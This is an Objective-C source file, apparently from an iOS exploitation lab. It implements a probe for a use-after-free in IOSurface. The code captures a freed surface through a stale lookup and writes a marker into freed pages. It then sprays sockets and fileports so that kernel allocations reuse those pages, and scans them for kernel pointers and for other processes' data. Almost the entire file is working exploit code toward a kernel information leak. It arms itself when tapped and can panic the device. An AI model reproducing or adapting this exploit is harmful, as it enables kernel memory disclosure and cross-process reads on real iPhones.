//
//  P194ZombieHunt.m — hold one zombie IOSurface and hunt kernel content (note 296 §57).
//
//  Device law from p193's ten runs (iPhone 12 23F77 + iPhone 17 24C65):
//  IOSurfaceLookup of a JUST-RELEASED sid can hand back the freed object
//  (GetID==sid, allocSize correct) whose backing pages are already freed
//  and read as ZERO through the still-valid user mapping — the zombie
//  window, on BOTH SKUs, at 6-85% of successful fetches. Two runs showed
//  the page-rebind variant (content = the NEXT surface's magic).
//
//  THIS PROBE (one tap, PANIC-POSSIBLE — a marker write into freed pages
//  can corrupt a future kernel allocation):
//    S1 (capture, no threads): retry loop { create 0x4000 victim, fill
//        magic(sid) into every qword, CFRelease, Lookup(sid) } until a
//        fetch returns content != magic. Then DISCRIMINATE: write one
//        marker qword through the mapping; a fresh Lookup(sid) that does
//        NOT show the marker = the write landed in freed pages = ZOMBIE
//        CONFIRMED (a fresh-recycled surface WOULD show it).
//    S2 (hunt, zombie held): baseline scan of the 0x4000 mapping; then
//        kernel-allocation churn rounds (socket create/close + fileport
//        spray — no own-surface churn, it would confound with our magic)
//        and a re-scan after every round. Any qword that becomes non-zero
//        is freed-page-reuse content: classify kernel-band
//        (0xfffffe00 / 0xffffffe0-0xffffffee / 0xfffffff0+) and the
//        guest magic 0x4B1D pattern (cross-process read candidate).
//    S3 (verdict): first kernel-band qword or guest magic = the kernel-
//        content / cross-process read receipt, with a 64-byte window
//        dumped around it. All-zero stays honest-negative.
//
//  Writes are limited to the single marker qword during discrimination.
//  hasKread stays NO (kread32 gate). Panic = receipt (.ips FIRST).
//
//  SELF-ARMING: the tap is the deliberate act. Documents/p194_noarm.txt
//  reverts to the manual arm law (then p194_arm.txt is required).
//

#import "P194ZombieHunt.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"

#import <Foundation/Foundation.h>
#import <dlfcn.h>
#import <fcntl.h>
#import <signal.h>
#import <setjmp.h>
#import <stdlib.h>
#import <string.h>
#import <sys/socket.h>
#import <unistd.h>
#import <mach/mach.h>

#define P194_BUILD   @"p194-zombiehunt-v1"
#define P194_TRIES   400000
#define P194_ROUNDS  8
#define P194_SOCKETS 2048

static sigjmp_buf p194_jmp;
static volatile int p194_in = 0;
static void p194_fault(int sig) {
    if (p194_in) { p194_in = 0; siglongjmp(p194_jmp, sig); }
    signal(sig, SIG_DFL); raise(sig);
}
static void p194_guards(void) {
    signal(SIGTRAP, p194_fault); signal(SIGSEGV, p194_fault);
    signal(SIGBUS, p194_fault);  signal(SIGILL, p194_fault);
}

typedef void *(*p194_create_t)(CFDictionaryRef);
typedef uint32_t (*p194_getid_t)(void *);
typedef void *(*p194_lookup_t)(uint32_t);
typedef void *(*p194_base_t)(void *);
typedef size_t (*p194_allocsz_t)(void *);
typedef kern_return_t (*p194_fileport_t)(int, mach_port_t *);

static p194_create_t  p194_sfCreate;
static p194_getid_t   p194_sfGetID;
static p194_lookup_t  p194_sfLookup;
static p194_base_t    p194_sfBase;
static p194_allocsz_t p194_sfAllocSz;
static p194_fileport_t p194_fileport;

static CFDictionaryRef p194_surf_dict(void) {
    int32_t w = 64, h = 64, bpe = 4, bpr = w * 4, as = w * h * 4; /* 0x4000 */
    const int32_t vv[5] = { w, h, bpe, bpr, as };
    const void *keys[5] = { CFSTR("IOSurfaceWidth"), CFSTR("IOSurfaceHeight"),
        CFSTR("IOSurfaceBytesPerElement"), CFSTR("IOSurfaceBytesPerRow"),
        CFSTR("IOSurfaceAllocSize") };
    CFNumberRef n[5];
    for (int i = 0; i < 5; i++) n[i] = CFNumberCreate(NULL, kCFNumberSInt32Type, &vv[i]);
    CFDictionaryRef d = CFDictionaryCreate(NULL, keys, (const void **)n, 5,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    for (int i = 0; i < 5; i++) CFRelease(n[i]);
    return d;
}

static uint64_t p194_magic(uint32_t sid) {
    return 0xC194000000000000ull | (uint64_t)sid | ((uint64_t)sid << 24);
}

#define P194_MARKER 0xDEADBEEFCAFEF00Dull
#define P194_GUEST_U16 0x4B1D   /* the guest-hold tile (LE 1d 4b repeating) */

static int p194_band(uint64_t q) {
    uint64_t hi = q >> 32;
    if (hi == 0xfffffe00) return 1;                                  /* kernel image */
    if (hi >= 0xffffffe0 && hi <= 0xffffffee) return 2;              /* kernel heap */
    if ((q >> 36) == 0xfffffff) return 3;                            /* kernel map */
    return 0;
}

/* read one guarded qword; returns 1 on fault */
static int p194_rq(volatile uint64_t *p, uint64_t *out) {
    if (sigsetjmp(p194_jmp, 1) == 0) {
        p194_in = 1;
        *out = *p;
        p194_in = 0;
        return 0;
    }
    p194_in = 0;
    return 1;
}

@implementation P194ZombieHunt

+ (NSString *)tap {
    NSMutableString *log = [NSMutableString string];
    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *logPath = [docs stringByAppendingPathComponent:@"p194_zombie_log.txt"];
    int lfd = open(logPath.UTF8String, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    void (^L)(NSString *) = ^(NSString *s) {
        [log appendString:s]; [log appendString:@"\n"];
        if (lfd >= 0) { const char *c = s.UTF8String; write(lfd, c, strlen(c)); write(lfd, "\n", 1); fcntl(lfd, F_FULLFSYNC); }
    };
    p194_guards();

    L([NSString stringWithFormat:@"=== p194 session %@ BUILD %@ ===",
       LabLocalMilitaryNow() ?: @"?", P194_BUILD]);
    L([NSString stringWithFormat:@"machine %@  os %@", [LabDeviceProfile machine] ?: @"?",
       [LabDeviceProfile osversion] ?: @"?"]);
    L(@"ZOMBIE HUNT: capture one freed-object fetch (p193 law), confirm it with a "
      @"marker write a fresh lookup cannot see, then read the freed pages through "
      @"the stale mapping while kernel allocations churn.");
    L(@"[!] PANIC-POSSIBLE (the marker write can corrupt a future allocation). "
      @"One tap per force-quit. Panic = receipt (.ips FIRST).");

    NSString *armPath = [docs stringByAppendingPathComponent:@"p194_noarm.txt"];
    if ([[NSFileManager defaultManager] fileExistsAtPath:armPath]) {
        NSString *armFile = [docs stringByAppendingPathComponent:@"p194_arm.txt"];
        if (![[NSFileManager defaultManager] fileExistsAtPath:armFile]) {
            L(@"[arm] kill switch present and no p194_arm.txt — MANUAL ARM LAW: "
              @"create Documents/p194_arm.txt and re-tap.");
            if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
            return log;
        }
    }
    L(@"[arm] SELF-ARMED (kill switch p194_noarm.txt absent — the tap is the deliberate act).");

    p194_sfCreate  = (p194_create_t)dlsym(RTLD_DEFAULT, "IOSurfaceCreate");
    p194_sfGetID   = (p194_getid_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetID");
    p194_sfLookup  = (p194_lookup_t)dlsym(RTLD_DEFAULT, "IOSurfaceLookup");
    p194_sfBase    = (p194_base_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetBaseAddress");
    p194_sfAllocSz = (p194_allocsz_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetAllocSize");
    p194_fileport  = (p194_fileport_t)dlsym(RTLD_DEFAULT, "fileport_makeport");
    L([NSString stringWithFormat:@"dlsym: create=%d getid=%d lookup=%d base=%d allocsz=%d fileport=%d",
       p194_sfCreate != NULL, p194_sfGetID != NULL, p194_sfLookup != NULL,
       p194_sfBase != NULL, p194_sfAllocSz != NULL, p194_fileport != NULL]);
    if (!p194_sfCreate || !p194_sfGetID || !p194_sfLookup || !p194_sfBase) {
        L(@"STOP: symbol resolution failed");
        if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
        return log;
    }

    /* ---- S1: capture + discriminate ---- */
    CFDictionaryRef d = p194_surf_dict();
    void *zombie = NULL;
    uint32_t zsid = 0;
    void *zbase = NULL;
    uint64_t foreignDump[8] = {0};
    int sawForeign = 0, sawZero = 0, sawIntact = 0, recycle = 0;
    L([NSString stringWithFormat:@"--- S1: capture loop (<= %d tries) ---", P194_TRIES]);
    for (int t = 0; t < P194_TRIES && !zombie; t++) {
        void *v = p194_sfCreate(d);
        if (!v) break;
        uint32_t sid = p194_sfGetID(v);
        void *b = p194_sfBase(v);
        uint64_t m = p194_magic(sid);
        if (b) { volatile uint64_t *w = (volatile uint64_t *)b;
                 for (size_t k = 0; k < 0x4000 / 8; k++) w[k] = m; }
        CFRelease(v);   /* last reference drops: the object dies, id stays hot */
        void *f = p194_sfLookup(sid);
        if (!f) continue;
        uint64_t q0 = 0;
        void *fb = p194_sfBase(f);
        int faulted = fb ? p194_rq((volatile uint64_t *)fb, &q0) : 1;
        if (faulted) { L([NSString stringWithFormat:@"  [try %d] fetch FAULTED reading base — logged, continuing", t]); CFRelease(f); continue; }
        if (q0 == m) { sawIntact++; CFRelease(f); continue; }
        if (q0 == 0) {
            sawZero++;
            /* discriminate: write one marker; a live recycled surface shows it */
            volatile uint64_t *w = (volatile uint64_t *)fb;
            *w = P194_MARKER;
            __sync_synchronize();
            void *f2 = p194_sfLookup(sid);
            uint64_t q2 = 1;
            int live = 0;
            if (f2) {
                void *b2 = p194_sfBase(f2);
                if (b2 && p194_rq((volatile uint64_t *)b2, &q2) == 0 && q2 == P194_MARKER)
                    live = 1;
                CFRelease(f2);
            }
            if (live) { recycle++; CFRelease(f); continue; }
            zombie = f; zsid = sid; zbase = fb;   /* keep the reference HELD */
            L([NSString stringWithFormat:@"  [try %d] ZOMBIE CONFIRMED sid=%u: marker write invisible to a fresh lookup — the mapping covers freed pages", t, sid]);
            break;
        }
        /* non-zero, not ours: foreign content — record and keep hunting */
        sawForeign++;
        volatile uint64_t *w = (volatile uint64_t *)fb;
        for (int k = 0; k < 8; k++) foreignDump[k] = w[k];
        CFRelease(f);
    }
    CFRelease(d);
    L([NSString stringWithFormat:@"S1 stats: intact=%d zero-then-recycled=%d zero-zombie=%d foreign-content=%d",
       sawIntact, recycle, zombie ? 1 : 0, sawForeign]);
    if (sawForeign && !zombie) {
        L(@"  last foreign-content read, 8 qwords through the mapping:");
        for (int k = 0; k < 8; k++)
            L([NSString stringWithFormat:@"    +0x%02x 0x%016llx%@", k * 8,
               (unsigned long long)foreignDump[k],
               p194_band(foreignDump[k]) ? @"   <-- kernel-band" : @""]);
    }
    if (!zombie) {
        L(@"no zombie captured this tap — honest negative (p193 hit rates say re-tap re-rolls it).");
        L(@"hasKread=NO. Panic = receipt (pull the .ips before re-tap).");
        if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
        return log;
    }

    /* ---- S2: the hunt ---- */
    L([NSString stringWithFormat:@"--- S2: hunt (zombie sid=%u held; %d churn rounds) ---", zsid, P194_ROUNDS]);
    {
        uint64_t q = 0;
        int base_nz = 0;
        for (size_t off = 0; off < 0x4000; off += 8) {
            if (p194_rq((volatile uint64_t *)((uint8_t *)zbase + off), &q) == 0 && q) base_nz++;
        }
        L([NSString stringWithFormat:@"baseline non-zero qwords in the zombie mapping: %d / 512", base_nz]);
    }
    int receipt = 0;
    for (int r = 0; r < P194_ROUNDS && !receipt; r++) {
        /* kernel-allocation churn: sockets + fileports (no own surfaces) */
        int sockOK = 0;
        for (int i = 0; i < P194_SOCKETS; i++) {
            int fd = socket(AF_INET6, SOCK_DGRAM, 0);
            if (fd < 0) continue;
            mach_port_t fp = MACH_PORT_NULL;
            if (p194_fileport) (void)p194_fileport(fd, &fp);
            if (fp != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), fp);
            close(fd);
            sockOK++;
        }
        /* scan */
        int nz = 0, band = 0, guest = 0;
        uint64_t firstQ = 0; size_t firstOff = 0;
        for (size_t off = 0; off < 0x4000; off += 8) {
            uint64_t q = 0;
            if (p194_rq((volatile uint64_t *)((uint8_t *)zbase + off), &q) != 0 || !q) continue;
            nz++;
            if (!firstQ) { firstQ = q; firstOff = off; }
            if (p194_band(q)) band++;
            const uint16_t *u16p = (const uint16_t *)((uint8_t *)zbase + off);
            if (u16p[0] == P194_GUEST_U16 && u16p[1] == P194_GUEST_U16) guest++;
        }
        L([NSString stringWithFormat:@"round %d: churn=%d sockets; mapping now non-zero=%d kernel-band=%d guest-magic=%d",
           r, sockOK, nz, band, guest]);
        if (band || guest) {
            receipt = 1;
            L(@"=== RECEIPT: freed-page reuse read through the stale mapping ===");
            L([NSString stringWithFormat:@"  first non-zero qword at +0x%03zx = 0x%016llx",
               firstOff, (unsigned long long)firstQ]);
            size_t w0 = firstOff > 0x20 ? firstOff - 0x20 : 0;
            for (size_t off = w0; off < w0 + 0x40 && off < 0x4000; off += 8) {
                uint64_t q = 0;
                if (p194_rq((volatile uint64_t *)((uint8_t *)zbase + off), &q) == 0)
                    L([NSString stringWithFormat:@"    +0x%03zx 0x%016llx%@", off,
                       (unsigned long long)q, p194_band(q) ? @"   <-- kernel-band" : @""]);
            }
            L(band ? @"  kernel-band values = freed-page reuse by a kernel allocation read "
                    @"through the zombie mapping — leak-class receipt (NOT hasKread; "
                    @"kread32 gate)."
                  : @"  guest magic in the zombie mapping = CROSS-PROCESS READ receipt "
                    @"(another process's surface content through our stale mapping).");
        }
    }
    if (!receipt)
        L(@"all rounds stayed zero — the freed pages were not re-taken by anything "
          @"readable this tap. Honest negative; re-tap re-rolls.");

    CFRelease(zombie);
    L(@"hasKread=NO. Panic = receipt (pull the .ips before re-tap).");
    if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
    return log;
}

@end
